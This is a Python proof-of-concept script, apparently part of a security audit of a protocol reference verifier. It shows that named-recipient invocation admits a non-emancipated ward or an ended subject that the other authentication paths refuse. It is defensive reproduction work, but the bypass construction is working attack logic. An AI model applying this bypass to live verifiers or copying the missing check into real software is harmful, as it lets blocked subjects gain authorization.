#!/usr/bin/env python3
"""
PoC NR-01 — Named-recipient authentication (SPEC-06 §4 Step 11a) skips the universal
origin / ward / end gate that every other `sets.auth` consumer enforces.

Scenario
  * `id/child-leo` is an origin-certified subject (history-detected `link.origin`, confirmed
    `0x0c` binding) — in the base fixture a non-emancipated WARD.
  * `id/alice` issues an ordinary sealed grant addressed to it BY NAME
    (`recipient.mode = "name"`), executor `id/mail-host-a`.
  * The subject's own `sets.auth` key signs `seallink-invocation/1`.

What the protocol says
  * SPEC-04 §5 `SL-ORIG-012`: a confirmed `seallink-end/1` "permanently closes all guardianship
    slots and refuses all future admission (`SUBJECT_ENDED`)".
  * SPEC-03 §5 `SL-IDEN-010`: non-emancipated wards "are forbidden from autonomous foreign
    authentication and MUST refuse `WARD_AUTONOMOUS_FORBIDDEN`"; named mode "runs the universal
    origin/rebind/end gate".
  * SPEC-03 §3.1: EVERY set-entry proof (`AuthEntryProof` ...) MUST be verified by the unified
    chain-anchored `verify_set_entry`; `vectors/RUNNERS.md` §3.2 states `SUBJECT_ENDED` and the
    active binding are "still checked" there.

What the verifier does
  * `verify_set_entry` / `verify_auth_challenge` on the SAME key + SAME proof: refuse
    (`ORIGIN_UNVERIFIED` without a bundle, `WARD_AUTONOMOUS_FORBIDDEN` for the ward,
    `SUBJECT_ENDED` once `seallink-end/1` is confirmed).
  * `verify_invocation` (`_verify_named_recipient_auth`): ADMIT in all three situations — the gate
    only fires when the recipient name carries a `0x13` voluntary rebind.

Exit status: 0 iff the bypass reproduces (both attacks admitted while all controls refuse).
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

GENESIS = rm.GENESIS_MAIN
SERVICE = "id/mail-host-a"


def _h32(label: str) -> str:
    return sl.sha256(f"poc-nr01:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-nr01-{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def build() -> dict[str, Any]:
    """Stitch the stock invocation fixture and the stock ward-origin fixture into ONE ledger view."""
    fx = rm._base_invocation_fixture()
    of = rm._base_origin_fixture()
    chain = of["chain"]  # tip 750100, carries the ward, guardians, registrar and all origin txs
    for sect in ("names", "txs", "blocks", "manifests"):
        for k, v in fx["chain"].get(sect, {}).items():
            assert k not in chain.setdefault(sect, {}), f"fixture collision in {sect}: {k}"
            chain[sect][k] = v
    fx["chain"] = chain

    ob = of["origin_bundle"]
    nb = ob["name_binding"]
    wname, wreg, wpol = nb["name"], nb["registration"], nb["owner_policy"]
    oid = of["_origin_id"]

    # The subject's own auth key, enrolled in its chain-pinned manifest.sets.auth with a live seal.
    auth_k = _kp("leo-auth")
    aseal_pol = {"kind": "key", "pk": _kp("leo-auth-seal")["comp"]}
    aseal_tx = _h32("leo-auth-seal-tx")
    chain["txs"][aseal_tx] = {
        "confirmed_height": 749900,
        "outputs": {"0": {"script_pubkey_hex": sl.compile_script_policy(aseal_pol)[0].hex()}},
    }
    aseal = {"script_policy": aseal_pol, "txid": aseal_tx, "vout": 0}
    ahead, aproofs = rm.make_salted_auth_set(
        wname, [{"key": auth_k["xonly"], "label": "leo-phone", "seal": aseal}], salt_prefix="poc-nr01"
    )
    man = {
        "network": "main",
        "owner": wname,
        "seq": 1,
        "sets": {"auth": {"seq": 1, "sha256": sl.content_addr(ahead)}},
        "type": "seallink-manifest/1",
    }
    man_h = sl.content_addr(man)
    cur = chain["names"][wname]
    chain["names"][wname] = sv.make_name_history(
        wname,
        wreg,
        wpol,
        {"link": {"origin": oid}, "m": {"h": man_h, "s": 1}},
        first_height=cur["updates"][0]["confirmed_height"],
        update_height=cur["updates"][-1]["confirmed_height"],
    )
    chain["manifests"][man_h] = man

    # Ordinary root grant from id/alice addressed to the origin-certified subject BY NAME.
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["recipient"] = {"mode": "name", "name": wname, "owner_policy": wpol, "registration": wreg}
    rm._reanchor_grant(fx, gp)
    fx["invocation"] = sl.sign_envelope(fx["invocation"]["payload"], [auth_k["sk"]])
    fx["bundle"]["manifests"][man_h] = man
    fx["bundle"]["recipient_manifest"] = man
    fx["bundle"]["recipient_auth_proof"] = aproofs[0]

    return {
        "fx": fx,
        "of": of,
        "chain": chain,
        "ob": ob,
        "oid": oid,
        "wname": wname,
        "auth_k": auth_k,
        "aproof": aproofs[0],
        "man": man,
        "man_h": man_h,
    }


def end_subject(ctx: dict[str, Any]) -> dict[str, Any]:
    """Confirm an authoritative seallink-end/1 (same construction as the stock SUBJECT_ENDED vector)."""
    of = ctx["of"]
    chain = ctx["chain"]
    end_env = sl.sign_envelope(
        {
            "basis_sha256": rm._h32("end-basis"),
            "genesis": GENESIS,
            "issued_at": 1795220000,
            "issuer": of["origin_bundle"]["origin"]["payload"]["issuer"],
            "network": "main",
            "origin_id": ctx["oid"],
            "reason": "dematerialization",
            "status_prev_outpoint": {"txid": rm._h32("ostat-tx"), "vout": 0},
            "type": "seallink-end/1",
        },
        [of["_keys"]["reg_cred"]["sk"]],
    )
    end_txid = rm._h32("end-spend-tx")
    chain["txs"][rm._h32("ostat-tx")]["outputs"]["0"]["spent_by_txid"] = end_txid
    chain["txs"][end_txid] = {
        "confirmed_height": 750050,
        "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex(),
        "outputs": {},
    }
    ended_ob = copy.deepcopy(ctx["ob"])
    ended_ob["end_record"] = end_env
    return ended_ob


def new_verifier(ctx: dict[str, Any]) -> sv.Tier1Verifier:
    return sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        operator_min_depth=1,
        trusted_origin_issuer_pins=ctx["of"]["trusted_origin_issuer_pins"],
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules=None,  # fail-closed default {"core"}
    )


def run_invocation(ctx: dict[str, Any], extra_bundle: dict[str, Any] | None = None) -> sv.VerifierResult:
    fx = ctx["fx"]
    bundle = copy.deepcopy(fx["bundle"])
    bundle.update(extra_bundle or {})
    return new_verifier(ctx).verify_invocation(
        fx["invocation"],
        bundle,
        sv.ChainView(copy.deepcopy(ctx["chain"])),
        sv.FencedJournal.from_dict({"journal_id": _h32("inv-journal")}),
        fx["executor_cfg"],
        actual_message_meta=fx["actual_message_meta"],
    )


def run_set_entry(ctx: dict[str, Any], origin_bundle: dict[str, Any] | None) -> sv.VerifierResult:
    return new_verifier(ctx).verify_set_entry(
        ctx["aproof"],
        "auth",
        ctx["wname"],
        sv.ChainView(copy.deepcopy(ctx["chain"])),
        owner_manifest=ctx["man"],
        journal=sv.FencedJournal.from_dict({"journal_id": _h32("set-journal")}),
        origin_bundle=origin_bundle,
    )


def run_auth_challenge(ctx: dict[str, Any], origin_bundle: dict[str, Any] | None) -> sv.VerifierResult:
    """The SAME auth key + SAME AuthEntryProof through seallink-auth-challenge/1 named mode at the SAME service."""
    now = ctx["chain"]["now"]
    nonce = _h32("auth-nonce")
    p = {
        "auth_alg": "bip340",
        "auth_pubkey": ctx["auth_k"]["xonly"],
        "expires_at": now + 60,
        "genesis": GENESIS,
        "issued_at": now - 10,
        "name": ctx["wname"],
        "network": "main",
        "nonce": nonce,
        "service_id": SERVICE,
        "type": "seallink-auth-challenge/1",
    }
    journal = sv.FencedJournal.from_dict({
        "journal_id": _h32("auth-journal"),
        "auth_nonces": {nonce: {"used": False, "service_id": SERVICE, "issued_at": now - 10, "expires_at": now + 60}},
    })
    return new_verifier(ctx).verify_auth_challenge(
        sl.sign_envelope(p, [ctx["auth_k"]["sk"]]),
        sv.ChainView(copy.deepcopy(ctx["chain"])),
        journal,
        SERVICE,
        {ctx["man_h"]: ctx["man"]},
        auth_proof=ctx["aproof"],
        origin_bundle=origin_bundle,
    )


def show(label: str, res: Any, expect: str) -> bool:
    got = res if isinstance(res, str) else (res.refusal_code or res.verdict)
    ok = got == expect
    print(f"  [{'ok' if ok else '!!'}] {label:<78} -> {got}  (expected by this PoC: {expect})")
    return ok


def main() -> int:
    ctx = build()
    ok = True

    print("== Controls: the subject really is an origin-certified, non-emancipated WARD ==")
    wst, oerr = new_verifier(ctx).verify_origin_and_status(ctx["ob"], sv.ChainView(copy.deepcopy(ctx["chain"])))
    ok &= show("verify_origin_and_status(origin_bundle)", oerr or f"capacity={wst['capacity']}", "capacity=ward")
    ok &= show("verify_set_entry(auth) WITHOUT origin bundle (unified gate demands origin proof)", run_set_entry(ctx, None), "ORIGIN_UNVERIFIED")
    ok &= show("verify_auth_challenge(named, same key+proof) WITHOUT origin bundle", run_auth_challenge(ctx, None), "ORIGIN_UNVERIFIED")
    ok &= show("verify_auth_challenge(named, same key+proof) WITH ward bundle", run_auth_challenge(ctx, ctx["ob"]), "WARD_AUTONOMOUS_FORBIDDEN")

    print("== Attack 1: the ward's own sets.auth key invokes a grant addressed to it by name ==")
    r1 = run_invocation(ctx)
    a1 = show("verify_invocation — NO origin bundle presented at all", r1, "ADMIT")
    r1b = run_invocation(ctx, {"origin_bundle": ctx["ob"], "origin_bundles_by_oid": {ctx["oid"]: ctx["ob"]}})
    a1 &= show("verify_invocation — ward origin bundle presented (still never evaluated)", r1b, "ADMIT")

    print("== Attack 2: authoritative seallink-end/1 confirmed (SUBJECT_ENDED), subject keeps invoking ==")
    ended_ob = end_subject(ctx)
    _, eerr = new_verifier(ctx).verify_origin_and_status(ended_ob, sv.ChainView(copy.deepcopy(ctx["chain"])))
    ok &= show("verify_origin_and_status(ended bundle)", eerr or "ADMIT", "SUBJECT_ENDED")
    ok &= show("verify_set_entry(auth) WITH ended bundle", run_set_entry(ctx, ended_ob), "SUBJECT_ENDED")
    ok &= show("verify_auth_challenge(named) WITH ended bundle", run_auth_challenge(ctx, ended_ob), "SUBJECT_ENDED")
    r2 = run_invocation(ctx)
    a2 = show("verify_invocation — no bundle (executor cannot even learn the subject ended)", r2, "ADMIT")
    r2b = run_invocation(ctx, {
        "origin_bundle": ended_ob,
        "recipient_origin_bundle": ended_ob,
        "origin_bundles_by_oid": {ctx["oid"]: ended_ob},
    })
    a2 &= show("verify_invocation — ENDED bundle presented under every bundle key", r2b, "ADMIT")

    # 2c: the SAME executor journal already holds the durable SUBJECT_ENDED closure for this origin
    # (SPEC-06 §4 Step 6d lists closed origins) — the recipient's origin is still never consulted.
    fx = ctx["fx"]
    v2 = new_verifier(ctx)
    j2 = sv.FencedJournal.from_dict({"journal_id": _h32("inv-journal-closed")})
    ch2 = sv.ChainView(copy.deepcopy(ctx["chain"]))
    _, cerr = v2.verify_origin_and_status(ended_ob, ch2, journal=j2)
    closed = j2.lookup_closure({"subject_id": ctx["oid"], "subject_kind": "origin"}) is not None
    ok &= show("executor journals durable origin closure first", f"{cerr}/closure={closed}", "SUBJECT_ENDED/closure=True")
    r2c = v2.verify_invocation(
        fx["invocation"], copy.deepcopy(fx["bundle"]), ch2, j2, fx["executor_cfg"], actual_message_meta=fx["actual_message_meta"]
    )
    a2 &= show("verify_invocation — same journal, AFTER the durable SUBJECT_ENDED closure", r2c, "ADMIT")

    print()
    if ok and a1 and a2:
        print("VULNERABLE: named-recipient admission ignores ward status and SUBJECT_ENDED of the recipient;")
        print("            a reservation was journaled:", bool(r2b.journal_writes))
        return 0
    print("NOT REPRODUCED (a control or an attack step deviated)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
